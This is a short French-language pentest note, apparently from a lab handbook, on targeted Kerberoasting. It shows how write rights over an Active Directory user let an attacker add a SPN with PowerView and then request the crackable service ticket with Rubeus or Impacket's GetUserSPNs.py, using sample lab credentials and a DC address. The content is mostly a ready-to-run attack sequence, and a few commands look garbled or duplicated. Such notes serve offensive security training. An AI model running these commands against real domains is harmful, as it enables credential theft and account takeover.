---
icon: ticket
---

# Kerberoasting via modification d’un SPN

### Principe

Si on possède des droits d’écriture sur un utilisateur, par exemple :

```
GenericWriteGenericAllWriteProperty
```

on peut lui ajouter un SPN.

Une fois le SPN ajouté, ce compte devient kerberoastable.

### Exemple avec `evy.marnia`

Dans ton lab, on imagine que `user1` possède un droit d’écriture sur :

```bash
evy.marnia
```

On ajoute un SPN :

{% code overflow="wrap" %}
```bash
Set-DomainObject -Identity evy.marnia -Set @{serviceprincipalname='test/testing'}
```
{% endcode %}

### Vérifier la création du SPN

{% code overflow="wrap" %}
```powershell
Get-NetUser -SPN Get-NetUser -SPN | select serviceprincipalname
```
{% endcode %}

On doit voir le SPN ajouté :

<figure><img src="../../.gitbook/assets/image (3286).png" alt=""><figcaption></figcaption></figure>

### Récupérer le ticket avec Rubeus

{% code overflow="wrap" %}
```bash
.\Rubeus.exe kerberoast
```
{% endcode %}

### Récupérer le ticket avec Impacket

```bash
GetUserSPNs.py whoami.local/user1:'Password1234' -dc-ip 172.16.0.100 -request
```

<figure><img src="../../.gitbook/assets/{6119E82D-86EA-4E4A-8802-F708731F4AD6}.png" alt=""><figcaption></figcaption></figure>
